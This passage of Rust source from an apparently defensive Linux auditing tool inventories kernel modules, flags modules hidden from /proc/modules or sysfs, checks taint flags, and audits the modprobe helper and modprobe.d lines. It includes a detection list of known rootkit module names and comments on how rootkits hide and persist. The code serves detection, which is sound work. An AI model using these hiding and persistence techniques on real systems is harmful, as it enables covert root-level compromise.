                out.push(ModFile { name: norm(stem), origin: origin(&r), indexed: indexed.contains(&r), path: r });
            }
        }
    }
    out.sort_by(|a, b| a.name.cmp(&b.name).then(a.path.cmp(&b.path)));
    out
}

/// The modules built into the kernel, from modules.builtin (one path per line).
pub fn builtin(root: &Root, dir: &str) -> BTreeSet<String> {
    root.read_string(&format!("{dir}/modules.builtin")).unwrap_or_default().lines().filter_map(|l| l.rsplit('/').next()).filter_map(ko_stem).map(norm).collect()
}

// ------------------------------------------------------------------------------- loaded modules

/// The loaded module names, from /proc/modules.
pub fn proc_modules(root: &Root) -> BTreeSet<String> {
    root.read_string("/proc/modules").unwrap_or_default().lines().filter_map(|l| l.split_whitespace().next()).map(str::to_string).collect()
}

/// Loadable modules as sysfs lists them (built-in modules have a directory too, but no
/// initstate).
pub fn sysfs_modules(root: &Root) -> BTreeSet<String> {
    root.list("/sys/module").into_iter().filter(|n| root.exists(&format!("/sys/module/{n}/initstate"))).collect()
}

/// Taint bit 12, O: a module built outside the kernel tree was loaded.
const TAINT_O: u64 = 1 << 12;
/// Taint bit 13, E: an unsigned module was loaded.
const TAINT_E: u64 = 1 << 13;

/// Do the two lists of loaded modules agree, and do the kernel's taint flags have a module to
/// account for them? A rootkit unlinks itself from the module list (which /proc/modules and
/// lsmod read) and sometimes from sysfs too; a module that was hidden or unloaded leaves its
/// taint flag behind.
pub fn visibility(root: &Root) -> Vec<Hit> {
    let mut v = Vec::new();
    let (p1, s1) = (proc_modules(root), sysfs_modules(root));
    if p1.is_empty() && s1.is_empty() {
        return v;
    }
    // a module loading or unloading between the reads isn't hidden: read again and keep what
    // differs both times
    let (p2, s2) = (proc_modules(root), sysfs_modules(root));
    for n in s1.difference(&p1).filter(|n| s2.contains(*n) && !p2.contains(*n)) {
        v.push(Hit::new(
            Level::Alert,
            "hidden",
            format!("module {n}"),
            "in /sys/module, missing from /proc/modules",
            "The module took itself off the kernel's module list, which /proc/modules and lsmod read, but left its sysfs entry. That is how LKM rootkits hide (ATT&CK T1014): Diamorphine does exactly this (list_del only, its source shows). Some, like KoviD, leave sysfs too, which only the taint check below can notice.",
        ));
    }
    for n in p1.difference(&s1).filter(|n| p2.contains(*n) && !s2.contains(*n)) {
        v.push(Hit::new(Level::Alert, "hidden", format!("module {n}"), "in /proc/modules, missing from /sys/module", "The module's sysfs entry was removed while it stays loaded: something is hiding it from tools that read sysfs."));
    }
    let tainted: u64 = root.read_string("/proc/sys/kernel/tainted").and_then(|t| t.trim().parse().ok()).unwrap_or(0);
    let taints: Vec<String> = p1.union(&s1).map(|n| root.read_string(&format!("/sys/module/{n}/taint")).unwrap_or_default()).collect();
    for (bit, flag, what) in [(TAINT_O, 'O', "built outside the kernel tree"), (TAINT_E, 'E', "unsigned")] {
        if tainted & bit != 0 && !taints.iter().any(|t| t.contains(flag)) {
            v.push(Hit::new(
                Level::Review,
                "taint",
                "/proc/sys/kernel/tainted",
                format!("{flag}: a module {what} was loaded, and no loaded module carries the flag"),
                "The flag stays set until reboot. Either that module was unloaded since (a DKMS rebuild, a test), or it is still in memory and hiding. dmesg from the time it loaded names it, unless the log was cleared.",
            ));
        }
    }
    v
}

// ------------------------------------------------------------------------------- settings

/// The autoload helper, module loading switch, signature enforcement, lockdown and command
/// line blocks, with anything wrong flagged.
pub fn settings(root: &Root) -> Vec<Hit> {
    let mut v = Vec::new();
    let read = |p: &str| root.read_string(p).map(|s| s.trim().to_string());
    if let Some(h) = read("/proc/sys/kernel/modprobe") {
        v.extend(helper(root, &h));
    }
    match read("/proc/sys/kernel/modules_disabled").as_deref() {
        Some("1") => v.push(Hit::new(Level::Info, "setting", "kernel.modules_disabled", "1", "No module can be loaded or unloaded until reboot.")),
        Some(x) => v.push(Hit::new(Level::Info, "setting", "kernel.modules_disabled", x, "Modules can be loaded. Setting 1 locks that until reboot (it can't be set back): good for servers whose modules are all loaded at boot.")),
        None => {}
    }
    if let Some(s) = read("/sys/module/module/parameters/sig_enforce") {
        let on = s == "Y";
        v.push(Hit::new(Level::Info, "setting", "module.sig_enforce", &s, if on { "Only modules with a valid signature load." } else { "Unsigned modules load and taint the kernel (E). Secure Boot with lockdown, or module.sig_enforce=1 on the command line, refuses them." }));
    }
    if let Some(l) = read("/sys/kernel/security/lockdown") {
        v.push(Hit::new(Level::Info, "setting", "lockdown", &l, "In integrity or confidentiality mode only signed modules load and kernel memory can't be written from user space."));
    }
    let cmdline = read("/proc/cmdline").unwrap_or_default();
    for (k, m) in cmdline_blocks(&cmdline) {
        let note = if k == "module_blacklist" { "The kernel refuses to load this module at all." } else { "kmod won't load this module (modprobe(8)); insmod still can." };
        v.push(Hit::new(Level::Info, "setting", format!("kernel command line {k}="), m, note));
    }
    v
}

/// kernel.modprobe: the kernel runs this as root whenever something asks for a module it
/// doesn't have (a socket family, a filesystem type). Pointing it elsewhere is a known way to
/// get root code run on demand.
pub fn helper(root: &Root, path: &str) -> Vec<Hit> {
    const PLACE: &str = "kernel.modprobe";
    if path.is_empty() {
        return vec![Hit::new(Level::Info, "setting", PLACE, "(empty)", "Module autoloading is off: the kernel never runs a helper to load modules on demand.")];
    }
    if !HELPERS.contains(&path) {
        return vec![Hit::new(Level::Alert, "setting", PLACE, path, "The kernel runs this program as root to load modules on demand. It is normally /sbin/modprobe; anything else runs whenever a program asks for a socket type or filesystem the kernel doesn't have loaded.")];
    }
    let mut v = Vec::new();
    match root.stat(path) {
        None => v.push(Hit::new(Level::Review, "setting", PLACE, path, "The helper doesn't exist, so modules don't load on demand. Whoever creates this file decides what runs as root when they are asked for.")),
        // Not owned by root, or writable by group or others.
        Some(m) if m.uid != 0 || m.mode & 0o022 != 0 => v.push(Hit::new(Level::Alert, "setting", PLACE, format!("{path} (owner uid {}, mode {:04o})", m.uid, m.mode), "Someone other than root can change the program the kernel runs as root.")),
        Some(_) => {
            let head = root.read(path).map(|b| b.into_iter().take(4).collect::<Vec<u8>>()).unwrap_or_default();
            // The real helper is the kmod binary; a script there can run anything.
            if head.starts_with(b"#!") {
                v.push(Hit::new(Level::Alert, "setting", PLACE, path, "The helper is a script, not the kmod program: it can run anything as root when a module is asked for."));
            } else {
                v.push(Hit::new(Level::Info, "setting", PLACE, path, "The usual helper."));
            }
        }
    }
    v
}

// ------------------------------------------------------------------------------- inventory

/// A module that is loaded or could be, with its state.
#[derive(Clone, Debug, Serialize)]
pub struct Avail {
    /// The module name.
    pub name: String,
    /// loaded, blocked, blacklisted, can load, or built in.
    pub state: &'static str,
    /// Where its file comes from (see ModFile::origin); "no file" for a loaded module without one.
    pub origin: &'static str,
    /// Its file, relative to the module directory.
    pub path: String,
    /// modules.dep lists the file.
    pub indexed: bool,
    /// What blocks it: a modprobe.d line or the kernel command line.
    pub by: String,
    /// The file that has it loaded at boot, if any.
    pub at_boot: String,
}

/// Everything the Kernel view's module tabs and `ctrlpanel modules` show.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Inventory {
    /// The running kernel's release.
    pub release: String,
    /// Its module directory, if there is one.
    pub dir: Option<String>,
    /// The module-related settings (see `settings`).
    pub settings: Vec<Hit>,
    /// Problems found, alerts first.
    pub findings: Vec<Hit>,
    /// Every modprobe.d line.
    pub config: Vec<Directive>,
    /// Every module, by name.
    pub modules: Vec<Avail>,
    /// Every loaded module with where it came from and a verdict, worst first (filled in by
    /// [`with_provenance`]).
    pub loaded: Vec<Prov>,
}

/// Everything about modules: settings, problems, modprobe.d, and every module that is loaded
/// or could be, with its state.
pub fn inventory(root: &Root) -> Inventory {
    let rel = release(root);
    let dir = module_dir(root, &rel);
    let config = directives(root);
    let cmdline = root.read_string("/proc/cmdline").unwrap_or_default();
    let blocks = cmdline_blocks(&cmdline);
    let loaded = proc_modules(root);
    // Module to the file that loads it at boot. Reversed before collecting, so that for a module
    // listed twice the first file wins (a later insert overwrites).
    let boot: BTreeMap<String, String> = crate::sys::startup::boot_modules(root).into_iter().map(|(m, f)| (norm(&m), f)).rev().collect();
    let (on_disk, built) = match &dir {
        Some(d) => (files(root, d), builtin(root, d)),
        None => (vec![], BTreeSet::new()),
    };
    let effective = || config.iter().filter(|d| d.shadowed_by.is_none());
    // What blocks each module (mask, or an install line that blocks) and what blacklists it; the
    // first effective line wins.
    let mut blocked: BTreeMap<String, String> = BTreeMap::new();
    let mut blacklisted: BTreeMap<String, String> = BTreeMap::new();
    for d in effective() {
        let m = norm(&d.module);
        match (d.cmd.as_str(), d.verdict) {
            ("mask", _) | ("install", Some(Verdict::Blocks)) => {
                blocked.entry(m).or_insert_with(|| d.place());
            }
            ("blacklist", _) => {
                blacklisted.entry(m).or_insert_with(|| d.place());
            }
            _ => {}
        }
    }
    // The command line: modprobe.blacklist= blacklists; module_blacklist= (the kernel refuses) and
    // modprobe.mask= block.
    for (k, m) in &blocks {
        let place = format!("kernel command line {k}=");
        if k == "modprobe.blacklist" { blacklisted.insert(m.clone(), place) } else { blocked.insert(m.clone(), place) };
    }
    let mut findings = Vec::new();
    for d in effective().filter(|d| d.verdict == Some(Verdict::Runs)) {
        findings.push(Hit::new(
            Level::Alert,
            "modprobe.d",
            d.place(),
            format!("{} {} {}", d.cmd, d.module, d.args),
            format!(
                "modprobe runs this through /bin/sh as root instead of {} the module, every time something asks for it, automatic loads included. A persistence spot that survives reboots without any unit or cron entry.",
                if d.cmd == "install" { "loading" } else { "unloading" }
            ),
        ));
    }
    let mut modules: Vec<Avail> = Vec::new();
    let mut names_on_disk = BTreeSet::new();
    for f in &on_disk {
        names_on_disk.insert(f.name.clone());
        // One state per module, the strongest first: loaded, then blocked, then blacklisted.
        let state = if loaded.contains(&f.name) {
            "loaded"
        } else if blocked.contains_key(&f.name) {
            "blocked"
        } else if blacklisted.contains_key(&f.name) {
            "blacklisted"
        } else {
            "can load"
        };
        let by = blocked.get(&f.name).or(blacklisted.get(&f.name)).cloned().unwrap_or_default();
        if !f.indexed {
            findings.push(Hit::new(
                if f.origin == "in-tree" { Level::Alert } else { Level::Review },
                "module file",
                format!("{}/{}", dir.as_deref().unwrap_or(""), f.path),
                &f.name,
                "modules.dep doesn't list this file, so it arrived after depmod last ran, by hand rather than from a package (which runs depmod). Files dropped into the kernel's own tree are how some rootkits get loaded at boot.",
            ));
        }
        modules.push(Avail { name: f.name.clone(), state, origin: f.origin, path: f.path.clone(), indexed: f.indexed, by, at_boot: boot.get(&f.name).cloned().unwrap_or_default() });
    }
    if dir.is_none() {
        findings.push(Hit::new(
            Level::Info,
            "module file",
            format!("kernel {rel}"),
            "no module directory for the running kernel",
            "Inside a container the modules belong to the host. Otherwise the running kernel's package was removed, so nothing new can load until a reboot into an installed kernel.",
        ));
    }
    for n in loaded.iter().filter(|n| dir.is_some() && !names_on_disk.contains(*n)) {
        findings.push(Hit::new(
            Level::Review,
            "module file",
            format!("module {n}"),
            "loaded, with no file for this kernel",
            "It was loaded from somewhere else (insmod with a path) or its file was removed afterwards. Legitimate after removing a package; otherwise find out where it came from.",
        ));
        modules.push(Avail { name: n.clone(), state: "loaded", origin: "no file", path: String::new(), indexed: false, by: String::new(), at_boot: boot.get(n).cloned().unwrap_or_default() });
    }
    for n in built {
        if !names_on_disk.contains(&n) {
            modules.push(Avail { name: n, state: "built in", origin: "in-tree", path: String::new(), indexed: true, by: String::new(), at_boot: String::new() });
        }
    }
    for (m, f) in &boot {
        if !names_on_disk.contains(m) && !loaded.contains(m) && dir.is_some() {
            findings.push(Hit::new(Level::Info, "boot", f, m, "Listed to load at boot, but there is no such module for this kernel."));
        }
    }
    modules.sort_by(|a, b| a.name.cmp(&b.name));
    findings.extend(visibility(root));
    // Alerts first.
    findings.sort_by_key(|a| a.level);
    Inventory { release: rel, dir, settings: settings(root), findings, config, modules, loaded: Vec::new() }
}

/// modinfo fields for module files, from `modinfo FILE...` output (blocks start at filename:).
pub fn parse_modinfo(out: &str) -> Vec<BTreeMap<String, String>> {
    let mut v: Vec<BTreeMap<String, String>> = Vec::new();
    for l in out.lines() {
        let Some((k, val)) = l.split_once(':') else { continue };
        let (k, val) = (k.trim().to_string(), sanitize(val.trim()));
        if k == "filename" {
            v.push(BTreeMap::new());
        }
        if let Some(cur) = v.last_mut() {
            // A key that repeats (alias, depends) has its values joined.
            cur.entry(k).and_modify(|e: &mut String| {
                e.push_str(", ");
                e.push_str(&val);
            }).or_insert(val);
        }
    }
    v
}

// ------------------------------------------------------------------------------- provenance

/// Names that known LKM rootkits load under (the compiled-in name lsmod and /sys/module show,
/// from the build's obj-m line, - written as _): the name, the family, and the source that
/// states it. Only names a source states are here. Left out on purpose: names inferred from
/// file names or too generic to tell apart from real modules (PUMAKIT's "audit", Skidmap's
/// "iproute" and "netlink", Mélofée's "intel_audio"), and families whose module name isn't
/// published (Drovorub, Syslogk).
///
/// A match is weak evidence on its own: each name is one Makefile line (Reptile and KoviD
/// make it a build variable), and most of these families unlink themselves from the module
/// list, which the hidden-module check catches whatever the name. A clean name proves nothing.
pub const ROOTKIT_NAMES: [(&str, &str, &str); 14] = [
    ("diamorphine", "Diamorphine", "github.com/m0nad/Diamorphine, Makefile obj-m"),
    ("reptile_module", "Reptile (payload)", "github.com/f0rb1dd3n/Reptile, kernel/Kbuild MODNAME; AhnLab ASEC 55785"),
    ("reptile", "Reptile (kmatryoshka loader)", "github.com/f0rb1dd3n/Reptile, kernel/kmatryoshka/Kbuild TARGET"),
    ("suterusu", "Suterusu", "github.com/mncoppola/suterusu, Makefile obj-m"),
    ("kovid", "KoviD", "github.com/carloslack/KoviD, Makefile OBJNAME"),
    ("adore_ng", "adore-ng", "github.com/yaoyumeng/adore-ng, Makefile obj-m"),
    ("singularity", "Singularity", "github.com/MatheuZSecurity/Singularity; Elastic Security Labs, Linux rootkits 2"),
    ("rkduck", "rkduck", "github.com/QuokkaLight/rkduck, Makefile obj-m"),
    ("enyelkm", "EnyeLKM", "github.com/therealdreg/enyelkm (mirror), Makefile obj-m"),
    ("rootkit", "Nuk3Gh0st (and many tutorial rootkits)", "github.com/juanschallibaum/Nuk3Gh0st, Makefile obj-m"),
    ("T1547006", "Atomic Red Team test module (T1547.006)", "redcanaryco/atomic-red-team atomics/T1547.006"),
    ("T1014", "Atomic Red Team test module (T1014)", "redcanaryco/atomic-red-team atomics/T1014"),
    ("vl_stealth", "VoidLink", "Elastic Security Labs, Illuminating VoidLink"),
    ("amd_mem_encrypt", "VoidLink (its decoy name: AMD memory encryption is built into the kernel, not a module)", "Elastic Security Labs, Illuminating VoidLink"),
];

/// How far a loaded module can be trusted, worst first.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Trust {
    /// Hidden from /proc/modules or from sysfs.
    Hidden,
    /// Its name is a known rootkit's.
    RootkitName,
    /// No file for this kernel, or a file depmod never indexed.
    NoFile,
    /// In the kernel's own directory but tainted as out-of-tree or unsigned.
    OddTaint,
    /// Built outside the kernel: DKMS, a kmod package, or a file in updates/ or extra/.
    ThirdParty,
    /// Shipped with the kernel.
    Kernel,
}

impl Trust {
    /// The verdict as the table shows it.
    pub fn label(self) -> &'static str {
        match self {
            Trust::Hidden => "HIDDEN",
            Trust::RootkitName => "ROOTKIT NAME",
            Trust::NoFile => "no known file",
            Trust::OddTaint => "odd taint",
            Trust::ThirdParty => "third-party",
            Trust::Kernel => "ships with Linux",
        }
    }

    /// How serious it is, for colors and the CLI's exit status.
    pub fn level(self) -> Level {
        match self {
            Trust::Hidden | Trust::RootkitName => Level::Alert,
            Trust::NoFile | Trust::OddTaint => Level::Review,
            Trust::ThirdParty | Trust::Kernel => Level::Info,
        }
    }
}

/// A loaded module: where it came from, what owns it, its taint, and how far to trust it.
#[derive(Clone, Debug, Serialize)]
pub struct Prov {
    /// The module name.
    pub name: String,
    /// The verdict.
    pub trust: Trust,
    /// Where its file is: in-tree, dkms, updates, extra, weak-updates, other, no file.
    pub origin: String,
    /// The package (or DKMS module) its file belongs to; empty when none was found.
    pub package: String,
    /// Its taint letters from /sys/module/NAME/taint.
    pub taint: String,
    /// Its file, relative to the module directory.
    pub path: String,
    /// What it is for, from where its file sits in the kernel tree (see [`kind_of`]).
    pub kind: &'static str,
    /// Why the verdict, in words.
    pub why: String,
    /// When its file arrived on this disk: the inode's change time (inode(7): set when the file
    /// is written or its attributes change, and not settable with touch); 0 when unknown.
    pub on_disk: i64,
    /// The file's modification time (kept from the build by package managers, so often older).
    pub modified: i64,
    /// When its package was installed (dpkg, rpm or pacman); 0 when unknown or not packaged.
    pub pkg_installed: i64,
    /// What uses it: references, dependent modules, devices it drives, mounts.
    pub usage: Usage,
}

/// Whether anything uses a loaded module, as far as the kernel shows.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, PartialOrd, Ord, Serialize)]
pub enum UseState {
    /// Something holds it: a reference, a module that depends on it, or a mounted file system.
    InUse,
    /// It drives a device now (a bound device in sysfs), even with no open references.
    Device,
    /// Nothing uses it now, but it is the kind the kernel loads on demand (firewall, crypto,
    /// file systems, network protocols), so it will likely be loaded again when needed.
    OnDemand,
    /// Nothing uses it and it drives no device: a candidate to unload or block.
    Idle,
    /// It can't be unloaded (no refcnt file: built in, or unloading is off), so it isn't judged.
    #[default]
    Fixed,
}

impl UseState {
    /// The USE column's word.
    pub fn label(self) -> &'static str {
        match self {
            UseState::InUse => "in use",
            UseState::Device => "drives a device",
            UseState::OnDemand => "on demand",
            UseState::Idle => "idle",
            UseState::Fixed => "can't unload",
        }
    }
}

/// The evidence behind a module's UseState.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Usage {
    /// /sys/module/NAME/refcnt (stable ABI: present only when the module can be unloaded).
    pub refcnt: Option<u32>,
    /// Modules that depend on it (/sys/module/NAME/holders).
    pub holders: Vec<String>,
    /// Devices bound to its drivers (/sys/module/NAME/drivers/BUS:DRIVER, then that driver's
    /// device links in /sys/bus/BUS/drivers/DRIVER).
    pub devices: Vec<String>,
    /// Mount points of a file system of its type.
    pub mounts: Vec<String>,
    /// The file that loads it at boot (modules-load.d), if one does.
    pub at_boot: String,
    /// Network interfaces of the link kind it provides (wireguard, vxlan, dummy...): they hold no
    /// reference, but unloading the module deletes them.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub ifaces: Vec<String>,
    /// The verdict.
    pub state: UseState,
}

/// The entries in a driver's sysfs directory that aren't devices.
const DRIVER_CONTROL: [&str; 7] = ["bind", "unbind", "new_id", "remove_id", "uevent", "module", "subsystem"];

/// The kinds the kernel loads by itself when something asks (request_module): a firewall rule,
/// a cipher, a file system type, a socket family. Idle ones are expected, not leftovers.
const ON_DEMAND: [&str; 4] = ["firewall", "crypto", "filesystem", "networking"];

/// What uses module `name`. `kind` is its kind (see [`kind_of`]); `mounts_text` is
/// /proc/self/mounts; `at_boot` the modules-load.d file that names it.
pub fn usage(root: &Root, name: &str, kind: &str, mounts_text: &str, at_boot: &str, ifaces: &[String]) -> Usage {
    let base = format!("/sys/module/{name}");
    let refcnt = root.read_string(&format!("{base}/refcnt")).and_then(|v| v.trim().parse().ok());
    let holders = root.list(&format!("{base}/holders"));
    let mut devices = Vec::new();
    for entry in root.list(&format!("{base}/drivers")) {
        // named BUS:DRIVER (pci:e1000e, usb:btusb)
        let Some((bus, drv)) = entry.split_once(':') else { continue };
        for d in root.list(&format!("/sys/bus/{bus}/drivers/{drv}")) {
            if !DRIVER_CONTROL.contains(&d.as_str()) {
                devices.push(format!("{bus} {d}"));
            }
        }
    }
    // a file system module serves the mounts of its type (nfs also serves nfs4)
    let mounts: Vec<String> = mounts_text
        .lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split_whitespace().collect();
            let t = f.get(2)?;
            (norm(t) == name || (name == "nfs" && t.starts_with("nfs"))).then(|| f[1].to_string())
        })
        .collect();
    let state = if refcnt.is_none() {
        UseState::Fixed
    } else if refcnt.unwrap_or(0) > 0 || !holders.is_empty() || !mounts.is_empty() || !ifaces.is_empty() {
        UseState::InUse
    } else if !devices.is_empty() {
        UseState::Device
    } else if ON_DEMAND.contains(&kind) || ["nf_", "nft_", "xt_", "ipt_", "ip6t_", "ebt_", "iptable_", "ip6table_"].iter().any(|p| name.starts_with(p)) {
        UseState::OnDemand
    } else {
        UseState::Idle
    };
    Usage { refcnt, holders, devices, mounts, at_boot: at_boot.to_string(), ifaces: ifaces.to_vec(), state }
}

/// When packages were installed: seconds since 1970 by package name. dpkg: its file list's
/// modification time (written at install or upgrade); rpm: INSTALLTIME; pacman: the local
/// database's %INSTALLDATE%. Only on the real system.
pub fn install_times(root: &Root, family: crate::distro::Family, pkgs: &[String]) -> BTreeMap<String, i64> {
    use crate::distro::Family;
    use std::os::unix::fs::MetadataExt;
    let mut m = BTreeMap::new();
    if pkgs.is_empty() {
        return m;
    }
    match family {
        Family::Debian => {
            // thousands of files: listed once, not for each package
            let info = root.list("/var/lib/dpkg/info");
            for p in pkgs {
                // the file list is NAME.list, or NAME:ARCH.list for a multi-arch package
                let base = p.split(':').next().unwrap_or(p);
                let mut cands = vec![format!("/var/lib/dpkg/info/{p}.list"), format!("/var/lib/dpkg/info/{base}.list")];
                cands.extend(info.iter().filter(|f| f.starts_with(&format!("{base}:")) && f.ends_with(".list")).map(|f| format!("/var/lib/dpkg/info/{f}")));
                if let Some(t) = cands.iter().find_map(|c| std::fs::metadata(root.p(c)).ok()).map(|md| md.mtime()) {
                    m.insert(p.clone(), t);
                }
            }
        }
        Family::Rhel if root.is_real() => {
            let refs: Vec<&str> = pkgs.iter().map(String::as_str).collect();
            let o = crate::util::run(&[&["rpm", "-q", "--qf", "%{NAME} %{INSTALLTIME}\n"][..], &refs].concat());
            for l in o.out.lines() {
                if let Some((n, t)) = l.split_once(' ')
                    && let Ok(t) = t.trim().parse::<i64>()
                {
                    m.insert(n.to_string(), t);
                }
            }
        }
        Family::Arch => {
            // /var/lib/pacman/local/NAME-VERSION-REL/desc: %NAME% then %INSTALLDATE%, a line each
            for d in root.list("/var/lib/pacman/local") {
                let Some(text) = root.read_string(&format!("/var/lib/pacman/local/{d}/desc")) else { continue };
                let field = |f: &str| text.split("\n\n").find_map(|b| b.strip_prefix(&format!("%{f}%\n")).map(|v| v.lines().next().unwrap_or("").to_string()));
                if let (Some(n), Some(t)) = (field("NAME"), field("INSTALLDATE"))
                    && pkgs.contains(&n)
                    && let Ok(t) = t.parse::<i64>()
                {
                    m.insert(n, t);
                }
            }
        }
        _ => {}
    }
    m
}

/// What a module is for, from its file's place in the kernel source tree (the module
/// directory mirrors it: kernel/drivers/net/..., kernel/fs/...). Files in updates/, extra/ or
/// weak-updates/ are matched on the rest of their path; a flat file there is "other".
pub fn kind_of(path: &str) -> &'static str {
    let mut p = path;
    for pre in ["kernel/", "updates/", "extra/", "weak-updates/", "dkms/"] {
        p = p.strip_prefix(pre).unwrap_or(p);
    }
    const KINDS: &[(&str, &str)] = &[
        ("drivers/net/wireless/", "wireless"),
        ("net/wireless/", "wireless"),
        ("net/mac80211/", "wireless"),
        ("drivers/bluetooth/", "bluetooth"),
        ("net/bluetooth/", "bluetooth"),
        ("drivers/net/", "network driver"),
        ("net/netfilter/", "firewall"),
        ("net/ipv4/netfilter/", "firewall"),
        ("net/ipv6/netfilter/", "firewall"),
        ("net/bridge/netfilter/", "firewall"),
        ("net/", "networking"),
        ("fs/", "filesystem"),
        ("drivers/gpu/", "graphics"),
        ("drivers/video/", "graphics"),
        ("drivers/media/", "camera / video"),
        ("sound/", "sound"),
        ("drivers/usb/", "USB"),
        ("drivers/hid/", "input"),
        ("drivers/input/", "input"),
        ("drivers/nvme/", "storage"),
        ("drivers/scsi/", "storage"),
        ("drivers/ata/", "storage"),
        ("drivers/block/", "storage"),
        ("drivers/md/", "storage"),
        ("drivers/mmc/", "storage"),
        ("drivers/virtio/", "virtualization"),
        ("drivers/vhost/", "virtualization"),
        ("drivers/hv/", "virtualization"),
        ("drivers/xen/", "virtualization"),
        ("arch/x86/kvm/", "virtualization"),
        ("virt/", "virtualization"),
        ("drivers/hwmon/", "sensors"),
        ("drivers/thermal/", "sensors"),
        ("drivers/iio/", "sensors"),
        ("drivers/platform/", "platform"),
        ("drivers/acpi/", "platform"),
        ("drivers/firmware/", "platform"),
        ("drivers/char/", "devices"),
        ("drivers/tty/", "devices"),
        ("drivers/i2c/", "devices"),
        ("drivers/pci/", "devices"),
        ("crypto/", "crypto"),
        ("arch/", "CPU"),
        ("drivers/cpufreq/", "CPU"),
        ("lib/", "library"),
        ("security/", "security"),
        ("kernel/", "core"),
        ("mm/", "core"),
        ("drivers/", "other driver"),
    ];
    KINDS.iter().find(|(pre, _)| p.starts_with(pre)).map_or("other", |(_, k)| k)
}

/// Whether a package that owns a module file is a kernel package: Debian and Ubuntu
/// linux-image-* and linux-modules-*, Red Hat's kernel and kernel-*, Arch's linux, linux-lts,
/// linux-zen and other linux-* kernels, Proxmox's pve-kernel-* and proxmox-kernel-*, Gentoo's
/// gentoo-kernel. A driver package (nvidia, zfs) is told apart by its out-of-tree taint.
pub fn kernel_package(pkg: &str) -> bool {
    let p = pkg.split(':').next().unwrap_or(pkg);
    p.starts_with("linux") || p.starts_with("kernel") || p.contains("-kernel")
}

/// What a module's taint letters mean (kernel admin-guide, tainted-kernels).
pub fn taint_words(t: &str) -> String {
    t.chars()
        .filter_map(|c| match c {
            'P' => Some("proprietary license"),
            'O' => Some("built outside the kernel tree"),
            'E' => Some("unsigned"),
            'F' => Some("force-loaded"),
            'C' => Some("staging driver"),
            'X' => Some("auxiliary (vendor-supported)"),
            'T' => Some("built with struct randomization"),
            _ => None,
        })
        .collect::<Vec<_>>()
        .join(", ")
}

/// DKMS builds: kernel module name → "DKMS package version", from
/// /var/lib/dkms/PACKAGE/VERSION/KERNEL/ARCH/module/NAME.ko*.
pub fn dkms_modules(root: &Root) -> BTreeMap<String, String> {
    let mut m = BTreeMap::new();
    let base = "/var/lib/dkms";
    for pkg in root.list(base) {
        for ver in root.list(&format!("{base}/{pkg}")).into_iter().filter(|v| v.chars().next().is_some_and(|c| c.is_ascii_digit())) {
            for k in root.list(&format!("{base}/{pkg}/{ver}")) {
                for arch in root.list(&format!("{base}/{pkg}/{ver}/{k}")) {
                    for f in root.list(&format!("{base}/{pkg}/{ver}/{k}/{arch}/module")) {
                        if let Some(stem) = ko_stem(&f) {
                            m.insert(norm(stem), format!("DKMS {pkg} {ver}"));
                        }
                    }
                }
            }
        }
    }
    m
}

/// The packages that own these module files (absolute paths): one dpkg-query, rpm or pacman
/// call for all of them. Only on the real system; files no package owns are left out.
pub fn owners(root: &Root, family: crate::distro::Family, paths: &[String]) -> BTreeMap<String, String> {
    use crate::distro::Family;
    let mut m = BTreeMap::new();
    if paths.is_empty() || !root.is_real() {
        return m;
    }
    // On a merged-/usr system /lib is a link to /usr/lib, and dpkg knows each file under the one
    // spelling its package used: ask for both and answer for the path as given.
    let alt = |p: &str| p.strip_prefix("/usr/lib/").map(|r| format!("/lib/{r}")).or_else(|| p.strip_prefix("/lib/").map(|r| format!("/usr/lib/{r}")));
    let mut asked: Vec<String> = paths.to_vec();
    if family == Family::Debian {
        asked.extend(paths.iter().filter_map(|p| alt(p)));
    }
    let refs: Vec<&str> = asked.iter().map(String::as_str).collect();
    let argv: Vec<&str> = match family {
        Family::Debian => [&["dpkg-query", "-S"][..], &refs].concat(),
        Family::Rhel => [&["rpm", "-qf", "--qf", "%{NAME}\n"][..], &refs].concat(),
        Family::Arch => [&["pacman", "-Qoq"][..], &refs].concat(),
        _ => return m,
    };
    let o = crate::util::run(&argv);
    match family {
        // "package: /path" (a diversion line starts with "diversion by")
        Family::Debian => {
            for l in o.out.lines().filter(|l| !l.starts_with("diversion")) {
                if let Some((pkg, path)) = l.split_once(": ") {
                    let path = path.trim();
                    let given = if paths.iter().any(|p| p == path) { path.to_string() } else { alt(path).unwrap_or_else(|| path.to_string()) };
                    m.insert(given, pkg.trim().to_string());
                }
            }
        }
        // one line per path, in order: a name, or "file ... is not owned by any package"
        _ => {
            for (p, l) in paths.iter().zip(o.out.lines()) {
                if !l.contains(' ') && !l.is_empty() {
                    m.insert(p.clone(), l.trim().to_string());
                }
            }
        }
    }
    m
}

/// The inventory with [`Inventory::loaded`] filled in: the packages owning the loaded
/// modules' files that didn't ship with the kernel are looked up first.
pub fn with_provenance(root: &Root, family: crate::distro::Family, mut inv: Inventory) -> Inventory {
    let dir = inv.dir.clone().unwrap_or_default();
    let paths: Vec<String> = inv.modules.iter().filter(|m| m.state == "loaded" && !m.path.is_empty()).map(|m| format!("{dir}/{}", m.path)).collect();
    inv.loaded = provenance(root, &inv, &owners(root, family, &paths));
    // when each file arrived, and when its package was installed
    let pkgs: Vec<String> = inv.loaded.iter().filter(|p| !p.package.is_empty() && !p.package.starts_with("DKMS ")).map(|p| p.package.clone()).collect::<BTreeSet<_>>().into_iter().collect();
    let installed = install_times(root, family, &pkgs);
    for p in &mut inv.loaded {
        if !p.path.is_empty() {
            use std::os::unix::fs::MetadataExt;
            if let Ok(md) = std::fs::metadata(root.p(&format!("{dir}/{}", p.path))) {
                p.on_disk = md.ctime();
                p.modified = md.mtime();
            }
        }
        p.pkg_installed = installed.get(&p.package).copied().unwrap_or(0);
    }
    inv
}

/// Every loaded module (hidden ones too) with its verdict, worst first. `owners` maps module
/// files (absolute) to packages; see [`owners`].
pub fn provenance(root: &Root, inv: &Inventory, owners: &BTreeMap<String, String>) -> Vec<Prov> {
    let dkms = dkms_modules(root);
    let ifaces = system_ifaces(root, inv.dir.as_deref().unwrap_or(""));
    let hidden: BTreeSet<String> = inv.findings.iter().filter(|h| h.kind == "hidden").filter_map(|h| h.place.strip_prefix("module ").map(str::to_string)).collect();
    let mut names: BTreeSet<String> = proc_modules(root);
